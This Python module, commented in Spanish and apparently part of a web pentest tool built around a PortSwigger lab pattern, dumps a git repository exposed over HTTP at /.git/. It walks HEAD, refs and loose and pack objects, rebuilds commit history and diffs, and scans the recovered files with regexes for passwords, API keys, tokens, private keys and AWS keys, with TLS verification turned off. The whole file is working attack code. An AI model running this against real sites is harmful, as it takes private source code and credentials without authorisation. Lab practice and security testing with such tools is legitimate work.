# Lógica para dumpear un repositorio git expuesto via HTTP.
# Patrón PortSwigger "Information disclosure in version control history":
# el servidor expone /.git/ y se pueden descargar los objetos uno a uno.
#
# Sin git externo: usa dulwich (Python puro) para parsear los objetos.

import io
import re
import zlib
from datetime import datetime, timezone

from dulwich.objects import ShaFile, Commit, Tree, Blob, Tag
from dulwich.pack import PackData, PackIndex

import httpx

TIMEOUT = 15.0
TOPE_OBJETO = 10_000_000  # 10 MB por objeto

# Patrones de secretos a buscar en blobs
_PATRONES_SECRETOS = [
    ("password",    re.compile(r"(?i)password\s*[=:]\s*(\S+)")),
    ("secret",      re.compile(r"(?i)secret\s*[=:]\s*(\S+)")),
    ("api_key",     re.compile(r"(?i)api[_-]?key\s*[=:]\s*(\S+)")),
    ("token",       re.compile(r"(?i)token\s*[=:]\s*(\S+)")),
    ("private_key", re.compile(r"-----BEGIN (RSA |EC |OPENSSH )?PRIVATE KEY-----")),
    ("aws_key",     re.compile(r"AKIA[0-9A-Z]{16}")),
    ("admin_pass",  re.compile(r"(?i)ADMIN_PASSWORD\s*[=:]\s*(\S+)")),
]


# ---------------------------------------------------------------------------
# Estado compartido (singleton, como BUSQUEDA en discovery.py)
# ---------------------------------------------------------------------------

class DumpGit:
    def __init__(self):
        self.version = 0
        self.estado = "inactivo"   # "descargando" | "listo" | "error"
        self.commits = []           # [{hash, hash_corto, autor, fecha, mensaje, padres, arbol}]
        self.objetos = {}           # {sha_hex: bytes}  — cache de raw (post-zlib)
        self.base = ""              # "https://sitio.com" sin trailing slash
        self.detener = False
        self.error = ""

    def cambio(self):
        self.version += 1

    def reset(self, base):
        self.base = base.rstrip("/")
        self.commits = []
        self.objetos = {}
        self.error = ""
        self.detener = False
        self.estado = "descargando"
        self.cambio()


DUMP = DumpGit()


# ---------------------------------------------------------------------------
# Helpers de URL y fetch
# ---------------------------------------------------------------------------

def url_objeto(base, sha):
    """URL de un loose object: base/.git/objects/XX/YYYY..."""
    return f"{base}/.git/objects/{sha[:2]}/{sha[2:]}"


async def _fetch_bytes(cliente, url):
    """GET sin headers extra. Devuelve bytes o None si no encontró / error."""
    try:
        r = await cliente.get(url)
        if r.status_code == 200 and len(r.content) <= TOPE_OBJETO:
            return r.content
        return None
    except httpx.HTTPError:
        return None


async def _fetch_text(cliente, url):
    raw = await _fetch_bytes(cliente, url)
    if raw is None:
        return None
    try:
        return raw.decode("utf-8", errors="replace")
    except Exception:
        return None


# ---------------------------------------------------------------------------
# Parseo de objetos git con dulwich
# ---------------------------------------------------------------------------

def parsear_objeto(raw_zlib):
    """Descomprime y parsea un loose object git.
    Devuelve {tipo, sha, obj} donde obj es una instancia dulwich.
    Lanza ValueError si no es un objeto válido."""
    try:
        raw = zlib.decompress(raw_zlib)
    except zlib.error as e:
        raise ValueError(f"zlib: {e}") from e
    # Formato: "<tipo> <size>\x00<data>"
    sep = raw.index(b"\x00")
    cabecera = raw[:sep].decode("ascii")
    tipo_str, _ = cabecera.split(" ", 1)
    datos = raw[sep + 1:]
    tipo_map = {"commit": Commit, "tree": Tree, "blob": Blob, "tag": Tag}
    if tipo_str not in tipo_map:
        raise ValueError(f"tipo desconocido: {tipo_str!r}")
    obj = tipo_map[tipo_str].from_raw_string(tipo_str.encode(), datos)
    return {"tipo": tipo_str, "obj": obj, "datos": datos}


def _sha_hex(obj):
    return obj.id.decode() if isinstance(obj.id, bytes) else obj.id


def _commit_a_dict(sha, commit_obj):
    autor = commit_obj.author.decode("utf-8", errors="replace")
    # Extrae solo nombre, sin email
    nombre = autor.split("<")[0].strip()
    ts = commit_obj.author_time
    tz = commit_obj.author_timezone
    fecha = datetime.fromtimestamp(ts - tz, tz=timezone.utc).strftime("%Y-%m-%d %H:%M")
    mensaje = commit_obj.message.decode("utf-8", errors="replace").strip().split("\n")[0]
    padres = [p.decode() if isinstance(p, bytes) else p for p in commit_obj.parents]
    arbol = commit_obj.tree.decode() if isinstance(commit_obj.tree, bytes) else commit_obj.tree
    return {
        "hash": sha,
        "hash_corto": sha[:8],
        "autor": nombre,
        "fecha": fecha,
        "mensaje": mensaje,
        "padres": padres,
        "arbol": arbol,
    }


# ---------------------------------------------------------------------------
# Dump de pack files (cuando no hay loose objects)
# ---------------------------------------------------------------------------

async def _intentar_packs(cliente, base, shas_faltantes, dump):
    """Descarga pack files y extrae los objetos pedidos."""
    info = await _fetch_text(cliente, f"{base}/.git/objects/info/packs")
    if not info:
        return
    for nombre in re.findall(r"pack-([0-9a-f]{40})\.pack", info):
        if dump.detener:
            return
        pack_url = f"{base}/.git/objects/pack/pack-{nombre}.pack"
        idx_url  = f"{base}/.git/objects/pack/pack-{nombre}.idx"
        pack_raw = await _fetch_bytes(cliente, pack_url)
        idx_raw  = await _fetch_bytes(cliente, idx_url)
        if not pack_raw or not idx_raw:
            continue
        try:
            pack = PackData.from_file(io.BytesIO(pack_raw), len(pack_raw))
            idx  = PackIndex.from_file(io.BytesIO(idx_raw))
        except Exception:
            continue
        for sha_bin in idx:
            sha = sha_bin.hex()
            if sha in shas_faltantes and sha not in dump.objetos:
                try:
                    offset = idx.object_index(sha_bin)
                    tipo_num, datos = pack.get_object_at(offset)
                    # Reconstruir raw zlib para guardarlo igual que un loose object
                    tipo_str = {1:"commit", 2:"tree", 3:"blob", 4:"tag"}.get(tipo_num)
                    if tipo_str:
                        raw = tipo_str.encode() + b" " + str(len(datos)).encode() + b"\x00" + datos
                        dump.objetos[sha] = datos  # guardamos datos directamente
                        # También guardamos el obj parseado en caché auxiliar
                        tipo_map = {"commit": Commit, "tree": Tree, "blob": Blob, "tag": Tag}
                        dump.objetos["_obj_" + sha] = tipo_map[tipo_str].from_raw_string(
                            tipo_str.encode(), datos)
                except Exception:
                    pass


# ---------------------------------------------------------------------------
# Corrutina principal
# ---------------------------------------------------------------------------

async def volcar_git(base, dump=None):
    """Descarga y parsea el repositorio git expuesto en 'base'.
    Llama dump.cambio() en cada actualización para que la UI refresque."""
    if dump is None:
        dump = DUMP
    dump.reset(base)

    async with httpx.AsyncClient(verify=False, follow_redirects=False, timeout=TIMEOUT) as cliente:
        # 1. HEAD → rama actual
        head_txt = await _fetch_text(cliente, f"{base}/.git/HEAD")
        if not head_txt:
            dump.estado = "error"
            dump.error = "No se pudo leer /.git/HEAD (¿no está expuesto?)"
            dump.cambio()
            return

        sha_inicio = None
        if head_txt.startswith("ref:"):
            rama = head_txt.split("refs/heads/", 1)[-1].strip()
            # 2a. Ref directa
            ref_txt = await _fetch_text(cliente, f"{base}/.git/refs/heads/{rama}")
            if ref_txt and re.fullmatch(r"[0-9a-f]{40}", ref_txt.strip()):
                sha_inicio = ref_txt.strip()
            if not sha_inicio:
                # 2b. packed-refs
                packed = await _fetch_text(cliente, f"{base}/.git/packed-refs")
                if packed:
                    for linea in packed.splitlines():
                        if linea.endswith(f"refs/heads/{rama}"):
                            sha_inicio = linea.split()[0]
                            break
        elif re.fullmatch(r"[0-9a-f]{40}", head_txt.strip()):
            sha_inicio = head_txt.strip()  # detached HEAD

        if not sha_inicio:
            dump.estado = "error"
            dump.error = "No se pudo obtener el hash del HEAD"
            dump.cambio()
            return

        # 3. BFS por commits
        pendientes = [sha_inicio]
        vistos = set()
        while pendientes and not dump.detener:
            sha = pendientes.pop(0)
            if sha in vistos:
                continue
            vistos.add(sha)

            raw = await _fetch_bytes(cliente, url_objeto(base, sha))
            if raw is None:
                # Intentar desde pack
                shas_set = {sha}
                await _intentar_packs(cliente, base, shas_set, dump)
                if "_obj_" + sha in dump.objetos:
                    obj = dump.objetos["_obj_" + sha]
                    info = _commit_a_dict(sha, obj)
                    dump.commits.append(info)
                    pendientes.extend(info["padres"])
                    dump.cambio()
                continue
            try:
                parsed = parsear_objeto(raw)
            except ValueError:
                continue
            if parsed["tipo"] != "commit":
                continue
            dump.objetos[sha] = parsed["datos"]
            info = _commit_a_dict(sha, parsed["obj"])
            dump.commits.append(info)
            pendientes.extend(info["padres"])
            dump.cambio()

        dump.commits.sort(key=lambda c: c["fecha"], reverse=True)
        dump.estado = "listo"
        dump.cambio()


# ---------------------------------------------------------------------------
# Árboles y blobs (se cargan bajo demanda)
# ---------------------------------------------------------------------------

async def cargar_arbol(base, sha_arbol, dump=None):
    """Carga un tree y devuelve lista de {nombre, tipo, sha}. Cachea en dump.objetos."""
    if dump is None:
        dump = DUMP
    if "_tree_" + sha_arbol in dump.objetos:
        return dump.objetos["_tree_" + sha_arbol]

    async with httpx.AsyncClient(verify=False, follow_redirects=False, timeout=TIMEOUT) as cliente:
        raw = await _fetch_bytes(cliente, url_objeto(base, sha_arbol))
    if raw is None:
        return []
    try:
        parsed = parsear_objeto(raw)
    except ValueError:
        return []
    if parsed["tipo"] != "tree":
        return []
    dump.objetos[sha_arbol] = parsed["datos"]
    entradas = []
    for item in parsed["obj"].items():
        nombre = item.path.decode("utf-8", errors="replace")
        # item.sha es hex ASCII bytes (b'304b2ace...'), decode() da el string sha
        sha = item.sha.decode("ascii") if isinstance(item.sha, bytes) else item.sha
        modo = item.mode
        tipo = "tree" if (modo & 0o40000) else "blob"
        entradas.append({"nombre": nombre, "tipo": tipo, "sha": sha})
    dump.objetos["_tree_" + sha_arbol] = entradas
    return entradas


async def cargar_arbol_recursivo(base, sha_arbol, prefijo="", dump=None):
    """Devuelve {ruta: sha_blob} de todos los blobs en el tree y sub-trees."""
    if dump is None:
        dump = DUMP
    entradas = await cargar_arbol(base, sha_arbol, dump)
    resultado = {}
    for e in entradas:
        ruta = f"{prefijo}{e['nombre']}"
        if e["tipo"] == "blob":
            resultado[ruta] = e["sha"]
        elif e["tipo"] == "tree":
            sub = await cargar_arbol_recursivo(base, e["sha"], ruta + "/", dump)
            resultado.update(sub)
    return resultado


async def cargar_blob(base, sha_blob, dump=None):
    """Devuelve el contenido del blob como str (UTF-8 best-effort)."""
    if dump is None:
        dump = DUMP
    if "_blob_" + sha_blob in dump.objetos:
        return dump.objetos["_blob_" + sha_blob]

    async with httpx.AsyncClient(verify=False, follow_redirects=False, timeout=TIMEOUT) as cliente:
        raw = await _fetch_bytes(cliente, url_objeto(base, sha_blob))
    if raw is None:
        return None
    try:
        parsed = parsear_objeto(raw)
    except ValueError:
        return None
    if parsed["tipo"] != "blob":
        return None
    texto = parsed["datos"].decode("utf-8", errors="replace")
    dump.objetos["_blob_" + sha_blob] = texto
    return texto


# ---------------------------------------------------------------------------
# Diff entre dos commits
# ---------------------------------------------------------------------------

async def diff_commits(base, sha_nuevo, sha_viejo=None, dump=None):
    """Devuelve un diff unidiff entre sha_nuevo y su padre (o sha_viejo)."""
    import difflib
    if dump is None:
        dump = DUMP

    if sha_viejo is None:
        commit_info = next((c for c in dump.commits if c["hash"] == sha_nuevo), None)
        sha_viejo = commit_info["padres"][0] if commit_info and commit_info["padres"] else None

    arbol_nuevo_sha = next((c["arbol"] for c in dump.commits if c["hash"] == sha_nuevo), None)
    arbol_viejo_sha = next((c["arbol"] for c in dump.commits if c["hash"] == sha_viejo), None) if sha_viejo else None

    archivos_nuevo = await cargar_arbol_recursivo(base, arbol_nuevo_sha, dump=dump) if arbol_nuevo_sha else {}
    archivos_viejo = await cargar_arbol_recursivo(base, arbol_viejo_sha, dump=dump) if arbol_viejo_sha else {}

    todas = sorted(set(archivos_nuevo) | set(archivos_viejo))
    lineas_diff = []
    for ruta in todas:
        sha_n = archivos_nuevo.get(ruta)
        sha_v = archivos_viejo.get(ruta)
        if sha_n == sha_v:
            continue
        blob_n = (await cargar_blob(base, sha_n, dump) or "").splitlines(keepends=True) if sha_n else []
        blob_v = (await cargar_blob(base, sha_v, dump) or "").splitlines(keepends=True) if sha_v else []
        if isinstance(blob_n, str):
            blob_n = blob_n.splitlines(keepends=True)
        if isinstance(blob_v, str):
            blob_v = blob_v.splitlines(keepends=True)
        diff = list(difflib.unified_diff(blob_v, blob_n,
                                         fromfile=f"a/{ruta}", tofile=f"b/{ruta}"))
        lineas_diff.extend(diff)

    return "".join(lineas_diff) if lineas_diff else "(sin cambios)"


# ---------------------------------------------------------------------------
# Escaneo de secretos
# ---------------------------------------------------------------------------

def escanear_secretos(dump=None):
    """Busca patrones de secretos en todos los blobs cacheados.
    Devuelve lista de {ruta, patron, fragmento}."""
    if dump is None:
        dump = DUMP
    hallazgos = []
    for clave, contenido in dump.objetos.items():
        if not clave.startswith("_blob_"):
            continue
        if not isinstance(contenido, str):
            continue
        ruta = clave[len("_blob_"):][:12]  # solo el sha como identificador
        for nombre_patron, regex in _PATRONES_SECRETOS:
            for m in regex.finditer(contenido):
                fragmento = m.group(0)[:80]
                hallazgos.append({
                    "sha": clave[len("_blob_"):],
                    "patron": nombre_patron,
                    "fragmento": fragmento,
                })
    return hallazgos
